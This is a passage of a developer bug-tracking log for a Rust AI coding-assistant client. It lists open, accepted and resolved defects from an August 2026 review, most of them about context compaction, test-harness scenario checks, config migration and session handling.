- `[BUG]` compaction-review-2026-08-26 #13: `multi-turn-history.toml` can pass with the history dropped — no `tools_forbidden`/`max_tool_calls`, so a turn-3 re-read is undetectable; `expect.max_steps = 24` equals the reachable ceiling (`max_steps = 8` × 3 turns) and can never trip; `min_pass_rate = 0.66` with `repeat = 2` is arithmetically 1.0. `→ sandbox/scenarios/live/multi-turn-history.toml`
- `[BUG]` compaction-review-2026-08-26 #14: multi-turn metrics mix two combining rules — `steps`/`tool_calls` sum across turns while `turn_end` and `semantic_hint` are plain assignments, so a 3-turn run whose turn 1 failed reports turn 3's outcome. `→ src/harness/metrics.rs` (`from_trace`)
- `[BUG]` compaction-review-2026-08-26 #15: the run deadline is armed inside `drive`, i.e. after `assemble`, so a cold semantic index eats wall clock the child's own `--timeout` never sees; past the parent's `timeout + 60` backstop the repeat is recorded as `setup_failed`, not `timed_out`. `→ src/harness/driver.rs`, `src/harness/scenario.rs` (`run_repeat`)
- `[BUG]` compaction-review-2026-08-26 #18: `auto_compact` is documented as the ladder's master switch, but rung 0 (`cap_tool_output`) is applied unconditionally in both `run_agent_loop` and `run_sub_agent` — only `tool_output_limit = 0` disables it, and that is documented nowhere. `→ src/agent/runner.rs`, `src/agent/sub_agent.rs`, `src/config/mod.rs`
- `[BUG]` compaction-review-2026-08-26 #19: mode 2's chunk loop `?`s on both the model call and `validate`, so a failure on chunk N discards the N-1 model calls already paid for and reports a single reason. `→ src/context/compact.rs` (`compact`)
- `[BUG]` compaction-review-2026-08-26 #20: `TOOL_RESULT_CHARS_FOR_SUMMARY` (2000, named "chars") is applied through `util::truncate_with_ellipsis`, whose parameter is `max_bytes` — Cyrillic tool output reaches the summariser at half the intended budget, and rung 0's `cap_tool_output` counts chars, so the ladder's two output limits are in different units. `→ src/context/summary.rs` (`render_transcript`), `src/util.rs`
- `[BUG]` compaction-review-2026-08-26 #21: `observed_facts` emits tool **names** only (`## Tools Used\n- shell, read_file`); §5.4 promises files, commands and error strings, and the measured 0.2% command survival is the whole reason that section exists. Compounded by `strip_tool_calls`, which removes the arguments from history before anything could extract them. `→ src/context/summary.rs` (`observed_facts`), `src/agent/tool_parser.rs`
- `[BUG]` compaction-review-2026-08-26 #22: `/default-compact` writes `[context] compact_mode` to disk through `save_config_then`, but nothing reloads `App.config` (only `CommandResult::ResetProvider` does), so the new default does nothing until restart. `→ src/commands/defs/default_compact.rs`, `src/commands/mod.rs` (`save_config_then`)
- `[BUG]` compaction-review-2026-08-26 #23: with `usable == 0` — the default on DeepSeek, which reports no window — `spawn_compaction` passes 0, `MODE1_HEAD_SHARE` yields a zero threshold, and mode 1 silently behaves as mode 3 while the status line says "mode 1". Noted in `.docs/context-compaction.md` §3.1, never surfaced to the user. `→ src/app/multichat.rs` (`spawn_compaction`), `src/context/modes.rs` (`plan`)
- `[BUG]` compaction-review-2026-08-26 #24: `Conversation.compact_mode` is not persisted and `handle_load_session` does not reset it, so a mode picked for one chat governs a different session loaded into the same slot. `→ src/app/conversation.rs`, `src/app/sessions.rs` (`handle_load_session`)
- `[BUG]` compaction-review-2026-08-26 #25 — **two thirds closed 2026-08-26, scope narrowed to the last third.** Order *is* now enforced (each heading is searched from where the previous one ended) and `## Work State`'s three subsections are part of `REQUIRED_SECTIONS`, so the flat and the shuffled form both fail — see RESOLVED. What remains: a reply echoing the `<template>` block verbatim still passes, because the placeholder text sits under headings in the right order and nothing distinguishes `- [one or two sentences: …]` from content. Cheap guard if it ever bites: reject a reply whose bullets are the template's own bracketed prompts. `→ src/context/summary.rs` (`validate`, `TEMPLATE`)
- `[BUG]` compaction-review-2026-08-26 #27: §3 promises "the tool call stays, only the body goes", but the runner stores `ChatMessage::assistant(&visible_text)` with `strip_tool_calls` already applied — only `ChatMessage.name` on the result survives, and both `compat_client` (`[tool result]\n…`) and `prompt.rs`'s history path (`[TOOL]\n…`) drop that too. `→ src/agent/runner.rs`, `src/provider/compat_client.rs`, `src/provider/prompt.rs`
- `[BUG]` compaction-review-2026-08-26 #28: `SessionReset` reports `before_tokens` from the provider's own session tally and `after_tokens` from `conversation_tokens` — two different measures presented to the user as one before/after comparison. `→ src/agent/runner.rs` (`reset_server_session`)
- `[BUG]` compaction-review-2026-08-26 #29: the GOAL evaluator calls `complete()` on the focused conversation's provider handle **unforked**; on DeepSeek its two-message request reads as a first conversational send, so it mints a fresh server session and zeroes `session_tokens` mid-conversation — the very number the ladder acts on. `→ src/app/goal.rs` (`spawn_goal_evaluation`)
- `[BUG]` review-2026-08-26 #14: `AppError::Custom(String)` has no `#[source]`, so the error chain is flattened into a string at all 39 `Custom(...)` sites. **Count corrected on re-verification:** only 4 sites are the bare `Custom(e.to_string())` the review describes (`debug_log.rs` ×2, `deepseek/endpoints.rs`, and `error.rs`'s own `From<Report>`), not 24 — most sites already add the path and the operation via `format!`. The lost `io::ErrorKind` is real; the "no file, no operation" framing is not. `→ src/error.rs`

## LOW

- `[BUG]` `/import` overwrites the session tag with `"Imported"`, losing any original tag/metadata. `→ src/commands/defs/import.rs`
- `[BUG]` Autocomplete file paths resolve against `current_dir()`, which can drift from `workspace_path` after a subprocess `cd`. `→ src/app/keys/autocomplete.rs`
- `[BUG]` `RagLimit` deserializer contract split: `visit_u64(0)` silently floors to `Fixed(1)` while `visit_i64(0)` hard-errors — behavior depends on which visitor the TOML backend invokes. Found 2026-07-15. `→ src/config/mod.rs`
- `[BUG]` `Conversations::remove` leaves `self.focused` dangling if the removed conversation is both focused and last → next `focused()` panics via `.expect`; guarded only by today's two call sites. Found 2026-07-15. `→ src/app/conversation.rs`
- `[BUG]` ACP mode: `PromptRequest.images` is parsed then silently dropped; stdout write failures are `.ok()`-swallowed so a half-closed pipe leaves the loop running completions and discarding responses forever. (ACP also has no tools and a hardcoded system prompt — owner decision pending, see AUDIT-2026-07-15.) Found 2026-07-15. `→ src/acp/server.rs`
- `[BUG]` MCP image content is dropped to `[Image: {mime}]` text; non-text/image/resource content types ignored. `→ src/mcp/client.rs`
- `[BUG]` `mcp__` uses `__` as separator → name collision possible if a server/tool name contains `__`. `→ src/mcp/manager.rs`
- `[BUG]` History deduplication only catches **consecutive** duplicates. `→ src/session.rs`
- `[BUG]` `"model"` field in the outgoing request body is a hardcoded literal `"deepseek-chat"`, ignoring the user's configured model. `→ src/provider/deepseek.rs`
- `[BUG]` Foreground child PID tracking is a single global slot (`AtomicU32`), not per-conversation — Esc/Ctrl+C in one conversation can kill a different conversation's foreground process; also an upward `tools`→`app` dependency. `→ src/app/mod.rs` (`FOREGROUND_CHILD_PID`) + `src/tools/shell.rs`
- `[BUG]` review-2026-08-26 #18: `copy_tree` (recursive `std::fs`, no `spawn_blocking`) runs inside the async `execute`, in the setup loop before each `tokio::spawn`. Blocks the worker polling `execute` and serialises the setup loop; on the multi-thread runtime already-spawned siblings keep running, so the review's "blocks the whole suite" overstates it. `→ src/harness/scenario.rs`
- `[BUG]` review-2026-08-26 #19 (informational): UTF-16 detection samples only the first 512 bytes and treats any byte < 0x20 as implausible in text, including ESC — dense-ANSI PTY output or a mid-stream encoding change can decode wrong. `→ src/util.rs`
- `[BUG]` review-2026-08-26 #20 (informational): `/serve` bearer-token comparison uses `==`, not constant-time — a timing channel on the key, exploitable only over a non-loopback exposure. `→ src/server/http.rs`
- `[BUG]` compaction-review-2026-08-26 #30: `turns` counts turns *started*, and `final_text` only updates on `AgentDone` for the root — a run that times out during turn 2 reports `turns = 2` with turn 1's answer as its final text. `→ src/harness/driver.rs` (`drive`)
- `[BUG]` compaction-review-2026-08-26 #31: `.memories/reference/CONFIG.md` and `README.md` still document the removed `[agent] max_context_messages` and the moved `auto_compact`, and neither mentions `[context]` at all; `sandbox/config.template.toml` has no `[context]` section either. `→ .memories/reference/CONFIG.md`, `README.md`, `sandbox/config.template.toml`
- `[BUG]` compaction-review-2026-08-26 #32: `cap_tool_output`'s result is always `limit + ~83` chars, so it *grows* its input whenever the overflow is smaller than its own marker (~83 chars) — the trade rung 1 now guards with `MIN_BODY_MARKER_RATIO`, missing at rung 0. `→ src/context/tool_output.rs`
- `[BUG]` compaction-review-2026-08-26 #33: the `ToolOutputCleared` arm writes `status_message` unconditionally, so a background turn's clearing overwrites the status of the chat the user is reading; the `SessionReset` arm directly below it guards on `focused_id()`. `→ src/app/mod.rs` (`handle_event`)
- `[BUG]` compaction-review-2026-08-26 #34: nothing ever deletes `data_dir/tool-output/**` — `ContextSpec::new` creates a per-session subdirectory and no cleanup path exists anywhere in the codebase. `→ src/context/spec.rs`
- `[BUG]` compaction-review-2026-08-26 #35 (informational): `read_file` reads any absolute path with no workspace restriction, and it is the tool the spill marker instructs the model to call. **Consistent with the project's existing trust model** — `bash`/`powershell` already run unrestricted by design (see WONTFIX below), so this is not a new capability; noted because the marker turns it into a routine, model-initiated read rather than one the user asked for. `→ src/tools/read_file.rs`
- `[BUG]` compaction-review-2026-08-26 #36: `context_used` is not cleared by `/clear` (`clear_chat_view` empties `messages` and leaves the counter), nor by `handle_load_session` — the `ctx:` indicator keeps reporting the old conversation's fullness until the next request re-measures. `→ src/app/mod.rs` (`clear_chat_view`), `src/app/sessions.rs`

## WONTFIX / ACCEPTED

- `[?]` compaction-review-2026-08-26 #37 — `budget_tokens` uses `chars / 3`, which still underestimates Cyrillic (~2 chars/token) and CJK (3-4× off), so the thresholds fire late on exactly the text the constant was picked to protect. **Owner decision 2026-08-26: keep 3 and wait for real `prompt_tokens`** rather than adding a tokenizer or a per-script factor. Recorded as a known limitation, not a defect to fix. `→ src/context/budget.rs` (`CHARS_PER_TOKEN`)

- ❌ **review-2026-08-26 #17 — REFUTED on re-verification.** The review claims `set_current_dir` (`driver.rs:236`) races live background tasks. It does not: nothing is spawned before that line — `MCPManager::new()` is at `:326`, `SemanticService::start` at `:341`, the first `spawn(TurnSpec)` at `:432`, and `exec` is a fresh process per run. The chdir stays process-global, which would matter only if `exec` ever ran in-process; not a defect today. `→ src/harness/driver.rs`

- `[?]` PoW runs DeepSeek's own wasm blob via `wasmtime` (heavy dep, repo blob). Native SHA-3 reimpl REJECTED by owner (2026-07): the workaround must execute upstream's solver as-is. The wasm is now embedded via `include_bytes!` (2026-07-03; a file in `assets/` still overrides for dev drop-ins). Remaining stretch: fetch the server-referenced wasm at runtime.
- `[?]` DeepSeek web API is reverse-engineered; may break on any server update. No SLA.
- `[?]` `bash`/`powershell` run arbitrary commands with no sandbox — by design; trust = tool-approval + `/whitelist`.

## RESOLVED / MOOT

- ✅ **compaction-review-2026-08-26 #4 — the context window was polled once at startup and never again** (found and fixed 2026-08-26). `App::new` asked `context_window()` on the provider it built and nothing ever asked again, so after `/providers` or `/models <id>` the ladder went on acting on the previous provider's number — measurement is the one layer that must not confidently report a wrong value. Every provider/model switch now goes through one function, `switch_provider`: it repoints the focused conversation, mints a fresh session id, and calls `invalidate_context_window` **synchronously** — the stored window drops to 0, which reads as "unknown" and switches the ladder off, the safe direction — before spawning the re-poll off the loop (invariant 1). A slow answer from the provider that was switched away from cannot land: `provider_window_epoch` is bumped by the invalidation and the spawned poll only sends `ContextWindowLearned` while its epoch still matches. Coverage is by construction, since all four paths already funnelled into `rebuild_provider`: `/providers` activate and remove (`app/keys/providers.rs`), the model picker (`app/keys/modal.rs`) and `/models <id>` (`app/providers.rs`) via `apply_model_switch`, and `CommandResult::ResetProvider` (`app/keys/dispatch.rs`). The one path that cannot re-poll — a model switch whose config save failed, so the handle still holds the old model — calls `invalidate_provider_context_window` and stops at unknown. Regressions: `switching_provider_forgets_the_old_window_and_re_polls`, `a_provider_that_cannot_say_leaves_the_window_unknown`, `a_slow_answer_from_the_previous_provider_is_dropped`. `→ src/app/mod.rs` (`switch_provider`, `invalidate_context_window`, `spawn_window_poll`, `provider_window_epoch`), `src/app/providers.rs` (`apply_model_switch`)
- ✅ **compaction-review-2026-08-26 #5 — moving `auto_compact` from `[agent]` to `[context]` switched the ladder back on for everyone who had turned it off** (found and fixed 2026-08-26). There is no `deny_unknown_fields`, so the stale key parsed fine and was dropped on the floor, `[context]` was absent, and the default is `true` — an upgrade silently reversed a deliberate answer, and the project's own test asserted the reversal. `config::parse` is now the single entry point for reading config text (`load`, `load_from`, and therefore `--config`, all go through it) and runs `apply_migrations` after the normal deserialize. The migration re-reads the raw text through `LegacyKeys`/`LegacyAutoCompact` probe structs whose field is `Option<bool>`, not `bool` — that is the whole trick, because only an `Option` tells an absent `[context] auto_compact` from an explicit `auto_compact = false`. An explicit `[context]` value always wins and nothing is announced; a legacy `[agent]` value is carried over only when `[context]` sets none, and then `Config.migration_notices` (a `#[serde(skip)]` field, never a config key) carries a line that `App::new` pushes as a `ChatMessage::ui_system` — the setting moved, your value was kept, the next save rewrites it under `[context]`. No `deny_unknown_fields` was added: an old config must keep loading. Regressions: `legacy_auto_compact_under_agent_section_is_migrated_and_announced`, `legacy_auto_compact_true_is_migrated_too`, `an_explicit_context_auto_compact_outranks_the_legacy_key`, `a_config_with_neither_key_is_untouched`, `loading_a_real_file_applies_the_migration` (the wiring, not just the parser). The old test that encoded the flip is gone. `→ src/config/mod.rs` (`parse`, `apply_migrations`, `LegacyKeys`, `migration_notices`), `src/app/mod.rs` (`App::new`)
- ✅ **compaction-review-2026-08-26 #6 — the prior summary reached the summariser twice** (found and fixed 2026-08-26). It went in as `<prior-summary>` *and* stayed in the working history, so it was inside `<conversation>` too: a repeated `/compact` paid a model call to summarise a summary against itself. `compact()` now takes the summary message **out of the working copy** before planning (`Cow`, so the no-summary case still borrows), which means it reaches the model exactly once, in the slot meant for it. Detection was tightened at the same time, because "starts with `[Context summary]`" is a string any message can carry: `prior_summary` requires role `User`, **not** `ui_only`, the `SUMMARY_PREFIX`, **and** a body that passes `summary::validate` — an assistant quoting the marker back, or a user pasting it, is not a summary of ours. The visible consequence: `/compact` twice with no turn in between ends with "Nothing to compact yet — there is only one turn." **before any model call**, where before it bought a second summary of the first. Regressions: `the_previous_summary_is_not_part_of_the_material_it_summarises` (asserts the prefix is absent from the `<conversation>` block, present as `<prior-summary>`, and that the rewritten history carries exactly one summary), `compacting_again_with_no_turn_between_costs_nothing` (asserts `fake.request(0).is_none()` — the summariser was never called), `only_a_summary_we_wrote_counts_as_the_prior_one`. `→ src/context/compact.rs` (`compact`, `prior_summary`, `SUMMARY_PREFIX`)
- ✅ **compaction-review-2026-08-26 #7 — mode 2 produced N stacked copies of the form instead of one summary** (found and fixed 2026-08-26). `summaries.join("\n\n")` handed the next agent eight `## Objective` headings and eight contradictory `## Next Move` lists. New `summary::merge` folds the chunk summaries section-wise into a single instance of the form: `section_lines` splits each chunk under the eight `REQUIRED_SECTIONS` headings (lines under any other heading belong to no section and are dropped), duplicate lines are dropped, `(none)`/empty placeholders never accumulate (`is_placeholder` strips list markers first, so `- (none)` and `1. (none)` count), an empty section gets exactly one `(none)` back — except `## Work State`, which only holds subsections — and `## Next Move` is taken from the **newest chunk that has a real one**, because several "do this next" lists in a row are contradictory orders, not a summary. Zero extra model calls. **A reduce pass was considered and rejected**, and the reason is recorded in the function's own doc comment: it would add a second all-or-nothing rejection point on top of the existing per-chunk `validate`, so a rejected reduce would discard every chunk call already paid for — which is the failure #7 describes, one level up. Regressions: `merged_chunks_are_one_form_that_keeps_what_each_chunk_reported` (every heading exactly once, every chunk's file present, the newest real next move wins and the older one is gone, three placeholders and not nine), `a_single_chunk_is_passed_through_untouched`, and end to end `many_chunks_still_produce_a_single_summary` in `compact.rs`, which asserts each heading appears once in the summary the history actually receives and that no chunk was dropped by the merge. `→ src/context/summary.rs` (`merge`, `section_lines`, `is_placeholder`, `NEXT_MOVE`, `WORK_STATE`), `src/context/compact.rs`
- ✅ **compaction-review-2026-08-26 #8 — every mode-2 chunk shared one provider session, so on DeepSeek chunk N was answered in the context of chunks 1..N-1** (found and fixed 2026-08-26). Same class as the `/compact` branch-pollution defect fixed hours earlier, one level down: the throwaway fork kept its server-side branch across the whole loop, so later chunks saw earlier chunks' transcripts upstream and summarised material that was not theirs. Now each chunk after the first calls `discard_remote_session()` then `reset()` before its request, and only when `provider.keeps_server_side_history()` — a local-history provider pays nothing. `compact`'s doc comment states the precondition the fix depends on: the handle **must** be a throwaway fork, because this drops sessions on it. Regression: `every_chunk_is_summarised_in_its_own_session` asserts `fake.resets() == calls - 1` against a `FakeProvider::server_side_history()`. `→ src/context/compact.rs` (`compact`), `src/provider/fake.rs` (`server_side_history`, `resets`)
- ✅ **compaction-review-2026-08-26 #11 — the harness driver ignored `ToolOutputCleared`** (fixed 2026-08-26 alongside the `[context]` scenario table; the documenting pass that closed #1/#2/#3/#16/#17 left this entry open because it was not on its list, and it is closed here on re-verification). A multi-turn harness history kept the bodies the TUI would have replaced with markers — the driver diverged from the TUI in exactly the dimension compaction is about, so turn 2 measured a history no user would ever have. `drive`'s event loop now has a `ToolOutputCleared` arm that calls `apply_cleared_tool_output` when the event belongs to the root conversation, and traces `cleared`/`freed_tokens` either way. The matching is **by tool-call id, never by index**, and the doc comment says why: the agent loop works on a copy with the `ui_only` messages dropped, so the two lists never line up. Regressions: `cleared_tool_output_is_applied_the_way_the_tui_applies_it`, `an_unknown_tool_call_id_clears_nothing`. Asserted end to end too — `rung-one-clears-tool-output.toml` requires at least one `harness.context.tool_output_cleared` record with `cleared ≥ 1`. `→ src/harness/driver.rs` (`drive`) — с 2026-08-27 логика живёт в `app::reduce::apply` / `Conversation::clear_tool_output`, своей копии в харнессе больше нет
- ✅ **compaction-review-2026-08-26 #26 — mode 1 dropped everything ahead of the first user message, and #25's order/subsection halves** (found and fixed 2026-08-26; two small ones from the same round). Mode 1 planned `head = starts[0]..starts[1]`, so `messages[0..first]` — anything before the first non-`ui_only` user message — was neither kept nor summarised, while modes 2 and 3 started at 0 and were fine. `plan` now takes `0..starts[1]`, with the reason in the code: whatever precedes the first user message is history too. Regression: `no_mode_silently_drops_a_message` builds a history led by a system message and asserts, for all three modes, that `head ∪ summarize ∪ tail` covers every index — a coverage check rather than a per-mode assertion, so it catches the next mode as well. Separately, `summary::validate` stopped using `contains`: `REQUIRED_SECTIONS` grew from five to **eight** (the three `## Work State` subsections are part of the form — a Work State without them is not one) and each heading is now searched from where the previous one ended, so order is enforced as the doc comment always claimed. Regressions: `a_work_state_without_its_subsections_is_not_a_work_state`, `the_form_is_refused_when_its_sections_arrive_out_of_order`, `a_truncated_reply_is_refused_rather_than_half_used`. The third part of #25 — a verbatim `<template>` echo passes — is **still open** and #25 stays in MEDIUM with its scope narrowed to that. `→ src/context/modes.rs` (`plan`), `src/context/summary.rs` (`validate`, `REQUIRED_SECTIONS`)

- ✅ **compaction-review-2026-08-26 #1 — no scenario could reach rung 1, 2 or 3; the ladder shipped with no automated test at all** (found and fixed 2026-08-26). Four things had to change before a scenario could even measure: `Scenario` gained a `[context]` table (`window`, `reserved_tokens`, `preserve_recent_tokens`, `tool_output_limit`, `auto_compact`), deserialised straight into `driver::ContextOverrides` so TOML keys and flags cannot drift; `exec` gained the matching flags (`--context-window`, `--context-reserved-tokens`, `--context-preserve-recent-tokens`, `--tool-output-limit`, `--auto-compact`), since every repeat is a separate process; `ContextOverrides::apply` layers them over the loaded config before anything reads it, and every field is optional, so a scenario without the table passes no flag and the child's own config keeps deciding; and the driver stopped hardcoding `provider_window: 0` — it now asks the provider in the background exactly as `App::new` does, records the answer as `harness.context.window`, and feeds it to both `ContextSpec::new` sites, with config still outranking it. `sandbox/config.template.toml` gained a `[context]` section (which also closes the `config.template.toml` half of #31). **Evidence, and the part that matters:** the new `sandbox/scenarios/mock/rung-one-clears-tool-output.toml` passes 2/2 with its `[context]` table, and with the window removed from **both** the scenario and the config it fails — `trace has 0 'context.prune' record(s)`, exit code 4. The test can fail; that is what makes it worth having. Mock and not live on purpose: `mock-provider` goes through `CompatClient`, so `keeps_server_side_history()` is false and rung 1 applies, where every DeepSeek scenario only ever produces `context.prune.skipped`. `→ src/harness/driver.rs` (`ContextOverrides`, `drive`), `src/harness/scenario.rs`, `src/harness/mod.rs`, `src/harness/mock.rs` (`context_length` in the model listing), `sandbox/config.template.toml`, `sandbox/scenarios/mock/rung-one-clears-tool-output.toml`
- ✅ **compaction-review-2026-08-26 #2 — a scenario reported PASS when the run never started** (found and fixed 2026-08-26). Every `Expect` field is optional and `Expect` is `#[serde(default)]`, so a `setup_failed` child cleared every check and `run_one` exited 0: `1/1 passed (100%)` over `status: setup_failed, turns: 0`. `Expect::check_ran_at_all` now fails a run that produced nothing to judge — `SetupFailed`, zero turns, or turns that started but ran no step — and the message carries the child's error and names the status to declare. The waiver is explicit and per status: only `status = "failed" | "timed_out" | "setup_failed"` excuses it, so `fails-cleanly-on-429` keeps working while a scenario expecting `completed` cannot inherit the exemption. Regressions: `a_run_that_never_started_fails_even_with_no_expectations`, `a_completed_run_with_no_steps_is_still_nothing_to_judge`, `expecting_completion_does_not_excuse_a_run_that_never_started`, `a_scenario_can_opt_in_to_expecting_a_failed_run`. The one committed scenario that had been passing vacuously — `sandbox/scenarios/live/reports-denied-tools.toml`, no `status`, `max_steps` and a `final_not_matches` regex both satisfied by an empty run — needs no edit: it wanted a real run all along and now has to get one. Same pass also added `[[expect.trace]]` (`action`, `min_count` defaulting to **1**, `max_count`, `field`, `min_total`, `max_total`), which is what lets a scenario assert a rung *fired* rather than that the run finished; an assertion that asserts nothing (a `field` with no bound, a bound with no `field`) is rejected at load time. `→ src/harness/scenario.rs` (`Expect::check`, `check_ran_at_all`, `check_trace`, `TraceExpect`)
- ✅ **compaction-review-2026-08-26 #3 and #16 — the 20000-token reserve switched the whole ladder off on small windows, and `max_tokens` was never consulted** (found and fixed 2026-08-26; one fix closes both). `usable()` returned `None` whenever the flat `reserved_tokens` swallowed the window, so on any window ≤ 20k — exactly the models that need compaction — the ladder and the `ctx:` indicator went silently dark. The reserve is now what `.docs/context-compaction.md` §4 always promised: `min(reserved_tokens, max_tokens)` (`ContextSpec::with_output_cap` → `bound_reserve`; `max_tokens = 0` means "unknown cap", leaving the configured value), and `ContextBudget::reserve()` caps it at half the window regardless — a reserve must never leave the conversation less room than the answer it holds back. `usable()` therefore returns `None` only for an unknown window: an 8k window with the default 20k reserve and `max_tokens = 4096` yields **4000** usable instead of nothing. Applied at all four `ContextSpec::new` sites (`app/mod.rs`, `app/multichat.rs`, both in `harness/driver.rs`), and `spec::budget_from_config` gives the two callers outside a turn — the status bar and `/compact` — the same rule from one place instead of a copy each. Regressions: `a_small_window_keeps_the_ladder_on`, `the_reserve_never_takes_more_than_half_the_window`, `max_tokens_bounds_the_reserve_of_a_turn`, `an_unknown_output_cap_leaves_the_configured_reserve_alone`, `a_turn_on_a_small_window_still_gets_a_budget`, `the_status_bar_path_applies_the_same_reserve_rule`. `→ src/context/budget.rs` (`reserve`, `usable`), `src/context/spec.rs` (`with_output_cap`, `bound_reserve`, `budget_from_config`), `src/tui/render/status.rs`, `src/config/mod.rs` (doc comment)
- ✅ **compaction-review-2026-08-26 #17 — the `ctx:` indicator printed a denominator it did not divide by** (found and fixed 2026-08-26). `percent_used()` divided by `usable` while `label()` printed the raw `window`, so 54000 used of a 128k window with a 20k reserve rendered as "50% of 128k" — two different windows in one string. `label()` now prints `usable`, the scale every ladder threshold is written against ("50% of 108k*"), and `BudgetSnapshot.window` is gone rather than left as a second number to pick the wrong one of. The `min(100)` clamp went with it: over budget the reading now runs past 100 ("150% of 8k*", capped only at `u8::MAX`), because a user whose conversation is 50% over its budget needs to see that, not a pinned 100%. The test that encoded the old behaviour (`label_marks_a_hand_set_window`) is rewritten as `label_prints_the_denominator_percent_used_divides_by`; `percent_used_reports_how_far_past_the_budget_it_is` covers the clamp. `→ src/context/budget.rs` (`BudgetSnapshot::label`, `percent_used`)

- ✅ **`/compact` had no guard against a running turn or a second `/compact`, and `CompactFinished` overwrote the history wholesale** (found 2026-08-26 by the five-agent compaction review, fixed the same day). The task rewrote a *snapshot* of the history taken at spawn time, so anything the user or a live turn added while the summariser ran was destroyed on arrival. Now `Conversation.compacting` holds the snapshot length: `spawn_compaction` refuses while the chat is streaming or already compacting, `end_compaction`/`swap_compacted` splice the newcomers onto the rebuilt history and refuse the swap outright if the history shrank underneath, the `JoinHandle` is stored so Ctrl+C/Esc can abort the run (which then reports "cancelled" rather than applying stale messages), and `swap_compacted` refreshes `context_used` so the indicator matches the new history. `→ src/app/conversation.rs` (`begin_compaction`/`end_compaction`/`swap_compacted`), `src/app/multichat.rs` (`spawn_compaction`), `src/app/mod.rs` (`CompactFinished`)
- ✅ **A failed rung-1 spill was silent, and the loss reached the saved session** (same review, same day). `clear_tool_bodies` replaced the body with a marker naming a file that had never been written — the model was told to `read_file` a path that did not exist, and the original output was gone from history for good. Now the spill task returns the indices it actually wrote, only those bodies are replaced, and `context.prune` carries `spill_failed=N`. Regression: `a_body_whose_spill_fails_is_never_replaced_by_a_marker`. `→ src/agent/runner.rs` (`clear_tool_bodies`)
- ✅ **Rung 2 cleared tool bodies *before* deciding whether the re-seed was worth it** (same review, same day), so both refusal paths — "still over usable" and a failed `reset()` — destroyed history for nothing, on a provider where a cleared body is never re-sent. The project's own test asserted that behaviour. Now the decision runs on a prospective estimate built from the pure `plan_prune`/`freed_tokens`/`marker_tokens` (nothing touched), and `clear_tool_bodies` runs only after `reset()` succeeds; the test is inverted to `assert!(!dir.exists(), "nothing may be spilled on the refusal path")`. `→ src/agent/runner.rs` (`reset_server_session`)
- ✅ **The rung-2 `still_over_usable` refusal repeated on every step of a turn** (same review, same day), re-running the whole estimate and — before the fix above — re-spilling each time. Now `CompactionState.reset_refused` makes a refusal stand for the turn, logged once. `→ src/agent/runner.rs` (`CompactionState`, `reset_server_session`)
- ✅ **Rung 1 had no minimum-body filter, so clearing a short result made the history longer** (same review, same day) — a body smaller than the marker that replaced it grew on "clearing", while `freed_tokens` cheerfully reported the old body as saved. Now `plan_prune` skips any victim whose body does not beat `marker_tokens` × `MIN_BODY_MARKER_RATIO` (2), and the floor is *derived* from the marker, path included, so it moves with the spill directory. Regression: `a_body_no_bigger_than_its_own_marker_is_left_alone`. `→ src/context/prune.rs` (`plan_prune`, `marker_tokens`)

- ✅ **`/compact` was a no-op on DeepSeek and polluted its live branch** (found 2026-08-26 by an agent reading the diff, hours after the code was written, not by a test). Two faults in one: `spawn_compaction` never checked `keeps_server_side_history()`, so on the project's main provider it rewrote a local history that is never resent — the same blind spot rung 1 had; and it summarised through the conversation's own provider handle, so the summariser prompt and its reply were written into the live server branch the user can open in the web UI. Fixed the same day: the summary now runs on a throwaway `fork()` that is discarded afterwards (`discard_remote_session`), and a successful compaction on a server-side-history provider calls `reset()` so the re-seeded session carries the summary instead of the branch it replaced. `→ src/app/multichat.rs` (`spawn_compaction`)
- ✅ **`SummaryError`'s doc comment described a fallback that does not exist** (same reading). It claimed the caller drops back to the mechanical rungs; no caller does — the history is left untouched and the reason is reported. Comment corrected to match. `→ src/context/summary.rs`

- ✅ **review-2026-08-26 #3 (Critical) — `max_context_messages`/`auto_compact` declared, defaulted, serialized, never read; no context trimming despite being configurable.** Closed 2026-08-26 by the whole compaction ladder (`.docs/context-compaction.md`, steps 1-6, all shipped the same day). `max_context_messages` is gone outright (step 1); `auto_compact` is rung 1's and rung 2's master switch (`ContextSpec.auto_compact`, `prune_tool_output`, `reset_server_session`). DeepSeek no longer "skips the whole ladder": rung 0 caps tool output at capture for every provider, and rung 2 re-seeds its server session above 90%, running rung 1's clearing first. **One qualification for the record:** rung 3 (the LLM summary) is manual by design — `/compact` — so "automatic trimming" means rungs 0-2 only; nothing summarises on its own, and that is the decision, not an omission. `→ src/config/mod.rs`, `src/context/`, `src/agent/runner.rs`
- ✅ **review-2026-08-26 #4 (High) — `/compact` was a stub presented as a feature** ("summary" = every user message's `content` joined with `"; "`, assistant/tool messages dropped, `.docs/TODO.md` listing it complete). Closed 2026-08-26: the stub is deleted and `/compact [1|2|3]` now runs rung 3 — three turn-aligned modes (`src/context/modes.rs`), a form-based prompt that is refused whole when a section is missing (`summary.rs`), one model call per chunk off the event loop (`compact.rs` + `App::spawn_compaction` → `AppEvent::CompactFinished`), per-chat mode plus `/default-compact` for the default. `.docs/TODO.md` corrected in the same pass. Caveat carried forward: never run live — unit tests over `FakeProvider` only — and see the two open HIGH entries above (DeepSeek no-op / branch pollution, stale doc comment). `→ src/commands/defs/compact.rs`, `src/commands/defs/default_compact.rs`
- ✅ **`pooprusteek exec --save-session` saved sessions with no assistant messages at all** (found 2026-08-26 while adding multi-turn scenarios). `harness/driver.rs`'s `drive` rebuilt its transcript from `AppEvent::AddMessage` only — but `run_agent_loop` never sends that event for assistant text, which streams as `AgentChunk` and is assembled into a `ChatMessage` by the TUI's own `Conversation::begin_assistant_message`/`append_chunk`/`discard_empty_assistant`. The driver listened for none of the three, so every session `exec --save-session` ever wrote was missing every answer the model gave — silently, since `RunOutcome` still reported the right `final_text` from `AgentDone`. Those files feed `harness mine --sessions` and the semantic history index, both of which had been training on a corpus with the assistant side removed since the harness shipped (2026-08-25). Fixed by having `drive` apply the same three events, to the same `Conversation` type the TUI uses, so a saved session (and turn two of a multi-turn run) sees exactly what the TUI would have recorded. Regression: `a_second_turn_is_sent_the_first_turns_history` (`src/harness/driver.rs`) asserts the second request literally contains the first turn's assistant answer. `→ src/harness/driver.rs`

